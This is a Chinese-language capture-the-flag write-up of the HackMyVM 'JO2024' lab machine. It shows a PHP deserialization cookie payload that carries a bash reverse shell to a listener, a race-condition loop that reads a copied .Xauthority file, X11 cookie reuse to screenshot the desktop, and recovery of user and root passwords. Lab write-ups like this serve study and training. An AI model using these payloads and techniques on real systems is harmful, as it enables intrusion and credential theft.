---
date: 2024-12-13T11:40:08+08:00
title : 'HackMyVM-JO2024'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ nmap -sVC -O -sT -p 22,80 192.168.31.84 -o nmapscan/nmap_tcp
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.2p1 Debian 2+deb12u3 (protocol 2.0)
| ssh-hostkey:
|   256 e7:ce:f2:f6:5d:a7:47:5a:16:2f:90:07:07:33:4e:a9 (ECDSA)
|_  256 09:db:b7:e8:ee:d4:52:b8:49:c3:cc:29:a5:6e:07:35 (ED25519)
80/tcp open  http    Apache httpd 2.4.61 ((Debian))
|_http-title: Paris 2024 Olympic Games
|_http-server-header: Apache/2.4.61 (Debian)
MAC Address: 08:00:27:A9:8C:85 (Oracle VirtualBox virtual NIC)

$ gobuster dir -u http://192.168.31.84 -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-lowercase-2.3-medium.txt -x html,php,bak,tmp,old,jpg,txt,zip
/index.php            (Status: 200) [Size: 7812]
/img                  (Status: 301) [Size: 312] [--> http://192.168.31.84/img/]
/preferences.php      (Status: 200) [Size: 3163]


$ echo "TzoxNToiVXNlclByZWZlcmVuY2VzIjoyOntzOjg6Imxhbmd1YWdlIjtzOjI6ImZyIjtzOjE1OiJiYWNrZ3JvdW5kQ29sb3IiO3M6NDoiI2RkZCI7fQ==" | base64 -d
O:15:"UserPreferences":2:{s:8:"language";s:2:"fr";s:15:"backgroundColor";s:4:"#ddd";}
```

反序列化漏洞

寻找一下注入点

```text
O:15:"UserPreferences":2:{s:8:"language";s:2:"id";s:15:"backgroundColor";s:4:"#ddd";}
TzoxNToiVXNlclByZWZlcmVuY2VzIjoyOntzOjg6Imxhbmd1YWdlIjtzOjI6ImlkIjtzOjE1OiJiYWNrZ3JvdW5kQ29sb3IiO3M6NDoiI2RkZCI7fQo=


O:15:"UserPreferences":2:{s:8:"language";s:54:"bash -c 'bash -i >& /dev/tcp/192.168.31.240/1234 0>&1'";s:15:"backgroundColor";s:4:"#ddd";}
TzoxNToiVXNlclByZWZlcmVuY2VzIjoyOntzOjg6Imxhbmd1YWdlIjtzOjU0OiJiYXNoIC1jICdiYXNoIC1pID4mIC9kZXYvdGNwLzE5Mi4xNjguMzEuMjQwLzEyMzQgMD4mMSciO3M6MTU6ImJhY2tncm91bmRDb2xvciI7czo0OiIjZGRkIjt9Cg==

$ nc -lvnp 1234
listening on [any] 1234 ...
connect to [192.168.31.240] from (UNKNOWN) [192.168.31.84] 33372
www-data@MiWiFi-RD04-srv:/$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

我们有去看家目录的权限，

```text
www-data@MiWiFi-RD04-srv:/home$ ls -la
total 12
drwxr-xr-x  3 root   root   4096 Jul 28 12:27 .
drwxr-xr-x 19 root   root   4096 Jul 29 16:04 ..
drwxr-xr-x 10 vanity vanity 4096 Dec 13 06:17 vanity

www-data@MiWiFi-RD04-srv:/home/vanity$ ls -la
total 76
drwxr-xr-x 10 vanity vanity 4096 Dec 13 06:17 .
drwxr-xr-x  3 root   root   4096 Jul 28 12:27 ..
-rw-------  1 vanity vanity  158 Dec 13 06:16 .Xauthority
lrwxrwxrwx  1 root   root      9 Jul 26 18:04 .bash_history -> /dev/null
-rw-r--r--  1 vanity vanity  220 Jul 29 13:48 .bash_logout
-rw-r--r--  1 vanity vanity 3526 Jul 29 13:48 .bashrc
drwxr-xr-x  7 vanity vanity 4096 Jul 29 13:48 .cache
drwx------ 13 vanity vanity 4096 Jul 29 15:47 .config
-rw-r--r--  1 vanity vanity   35 Jul 29 13:48 .dmrc
-rw-------  1 vanity vanity   36 Jul 29 13:48 .lesshst
drwxr-xr-x  3 vanity vanity 4096 Jul 29 13:48 .local
-rw-r--r--  1 vanity vanity  807 Jul 29 13:48 .profile
drwx------  2 vanity vanity 4096 Jul 29 14:40 .ssh
-rw-r--r--  1 vanity vanity    8 Jul 29 13:48 .xprofile
drwxr-xr-x  2 vanity vanity 4096 Jul 29 13:48 Desktop
drwxr-xr-x  2 vanity vanity 4096 Jul 29 13:48 Documents
drwxr-xr-x  2 vanity vanity 4096 Jul 29 13:48 Images
-rwxr-xr-x  1 vanity vanity  557 Jul 29 15:44 backup
drwx------  2 vanity vanity 4096 Jul 29 13:48 creds
-rwx------  1 vanity vanity   33 Jul 29 13:48 user.txt

www-data@MiWiFi-RD04-srv:/tmp$ ./pspy64
2024/12/13 07:08:01 CMD: UID=1000  PID=5888   | /bin/bash /home/vanity/backup

www-data@MiWiFi-RD04-srv:/$ cat /home/vanity/backup
#!/bin/bash

SRC="/home/vanity"
DEST="/backup"

rm -rf /backup/{*,.*}

echo "Starting copy..."
find "$SRC" -maxdepth 1 -type f ! -name user.txt | while read srcfile; do
    destfile="$DEST${srcfile#$SRC}"
    mkdir -p "$(dirname "$destfile")"
    dd if="$srcfile" of="$destfile" bs=4M

    md5src=$(md5sum "$srcfile" | cut -d ' ' -f1)
    md5dest=$(md5sum "$destfile" | cut -d ' ' -f1)
    if [[ "$md5src" != "$md5dest" ]]; then
        echo "MD5 mismatch for $srcfile :("
    fi
    chmod 700 "$destfile"

done


echo "Copy complete. All files verified !"
```

我们可以知道并没有直接赋予700的权限，所以我们可以通过卡时间进行读取到里面的东西

```text
$ for i in $(seq 10000);do /tmp/busybox_64 xxd /backup/.Xauthority | tee -a logs; done
```

一遍不行就多运行几遍，因为这个是看运气和性能的

```text
www-data@MiWiFi-RD04-srv:/tmp$ cat logs
00000000: 0100 0006 6465 6269 616e 0002 3131 0012  ....debian..11..
00000010: 4d49 542d 4d41 4749 432d 434f 4f4b 4945  MIT-MAGIC-COOKIE
00000020: 2d31 0010 e23e 37c8 0ab2 4558 4a5b f010  -1...>7...EXJ[..
00000030: c6d3 6685 0100 0006 6465 6269 616e 0001  ..f.....debian..
00000040: 3000 124d 4954 2d4d 4147 4943 2d43 4f4f  0..MIT-MAGIC-COO
00000050: 4b49 452d 3100 10f9 9d8e bcf0 f56d 8f00  KIE-1........m..
00000060: 036c 4aac edb2 0c01 0000 0a6a 6f32 3032  .lJ........jo202
00000070: 342e 686d 7600 0130 0012 4d49 542d 4d41  4.hmv..0..MIT-MA
00000080: 4749 432d 434f 4f4b 4945 2d31 0010 5daa  GIC-COOKIE-1..].
00000090: c313 2f04 1566 b1ef af04 88fd 2c9e       ../..f......,.
```

把他进行hashdump转换

然后我们保存在kali后下载到

```text
www-data@MiWiFi-RD04-srv:/tmp$ xauth
Using authority file /tmp/x.x
xauth> list
debian/unix:11  MIT-MAGIC-COOKIE-1  e23e37c80ab245584a5bf010c6d36685
debian/unix:0  MIT-MAGIC-COOKIE-1  f99d8ebcf0f56d8f00036c4aacedb20c
jo2024.hmv/unix:0  MIT-MAGIC-COOKIE-1  54ac00c1bc8fae519558a79fd4235608
xauth> exit
www-data@MiWiFi-RD04-srv:/tmp$ xwd -root -screen -silent -display :0 > s.xwd
Authorization required, but no authorization protocol specified

xwd:  unable to open display ':0'
```

这里我遇到了一个小米的历史遗留问题，搞了一天，最后在云哥的帮助下终于定位了原因

小米有一个历史遗留问题，如果你是用的vbox之类的虚拟机，使用的是桥接模式，那么小米路由器会将你的机器会在分发的时候将它的hostname修改为类似MiWiFi-RD04-srv这样的东西

然后这个东西导致了DHCP端理解错误，修改了hostname

但是xauth有hostname的验证，否则这是不通过cookie的，会显示以上的信息

不仅会失败，而且实际上所有使用 X11 协议与图形服务器通信的程序都会失败。X11 使用 Xauth 协议对连接的客户端进行身份验证。当您通过某种显示管理器登录时，将创建一个身份验证 Cookie 并将其写入您的文件中。该文件由 X11 客户端读取，并且其中可用的 cookie 用于对连接进行身份验证。geditMIT-MAGIC-COOKIE-1~/.Xauthority

文件中的 Cookie 列表可使用以下方式显示：~/.Xauthorityxauth list

```text
$ xauth list
localhost:1012  MIT-MAGIC-COOKIE-1  bd988401cbf8xxxxxxxxxxxxxxxxxxxx
some.host.example.com/unix:1012  MIT-MAGIC-COOKIE-1  bd988401cbf8xxxxxxxxxxxxxxxxxxxx
```

如果更改主机名，X11 客户端库将无法再在身份验证数据库中找到匹配的 Cookie，并且 X11 服务器将拒绝未经身份验证的连接（除非另有配置）。

您可以做的是使用 ：xauth

```text
$ xauth add "$(hostname)/unix:0" MIT-MAGIC-COOKIE-1 bd988401cbf8xxxxxxxxxxxxxxxxxxxx
$(hostname)展开为命令的结果，并对应于设置为 的环境变量。如果是另一个显示编号，例如 ，则应相应地将添加的主机条目更改为 。另请注意，要添加的 Cookie 的值应与现有 Cookie 的值匹配。hostnameunix:0DISPLAY:0.0:ddd.0"($hostname)/unix:ddd"
```

如果当时没有打开终端仿真器，并且由于身份验证错误而无法打开终端仿真器，则可以切换到控制台（文本模式），登录并执行上述命令。

所以我们使用

```text
www-data@MiWiFi-RD04-srv:/tmp$ xauth add MiWiFi-RD04-srv/unix:0  MIT-MAGIC-COOKIE-1 54ac00c1bc8fae519558a79fd4235608
www-data@MiWiFi-RD04-srv:/tmp$ xauth
Using authority file /tmp/x.x
xauth> list
debian/unix:11  MIT-MAGIC-COOKIE-1  e23e37c80ab245584a5bf010c6d36685
debian/unix:0  MIT-MAGIC-COOKIE-1  f99d8ebcf0f56d8f00036c4aacedb20c
jo2024.hmv/unix:0  MIT-MAGIC-COOKIE-1  54ac00c1bc8fae519558a79fd4235608
MiWiFi-RD04-srv/unix:0  MIT-MAGIC-COOKIE-1  54ac00c1bc8fae519558a79fd4235608

www-data@MiWiFi-RD04-srv:/tmp$ xwd -root -screen -silent -display :0 > screenshot.xwd
www-data@MiWiFi-RD04-srv:/tmp$ convert screenshot.xwd > 1.png
```

上传到本地

```text
vanity:xd0oITR93KIQDbiD

$ ssh vanity@192.168.31.56
vanity@MiWiFi-RD04-srv:~$ id
uid=1000(vanity) gid=1000(vanity) groups=1000(vanity),100(users)

vanity@MiWiFi-RD04-srv:~$ cat user.txt
e2cb9d6e0899cde91130ca4b37139021

vanity@MiWiFi-RD04-srv:~$ sudo /usr/local/bin/php-server.sh &
[1] 52905
[Fri Dec 13 13:53:22 2024] PHP 8.2.20 Development Server (http://0.0.0.0:8000) started
```

访问8000端口，可以看到发送了两个包，其中一个的respond给了root的password

```text
LightningBolt123

vanity@MiWiFi-RD04-srv:~$ su
root@MiWiFi-RD04-srv:~# id
uid=0(root) gid=0(root) groups=0(root)

root@MiWiFi-RD04-srv:~# cat root.txt
cbd60dab37bc85e1f7ea4b5c9c4eed90
```
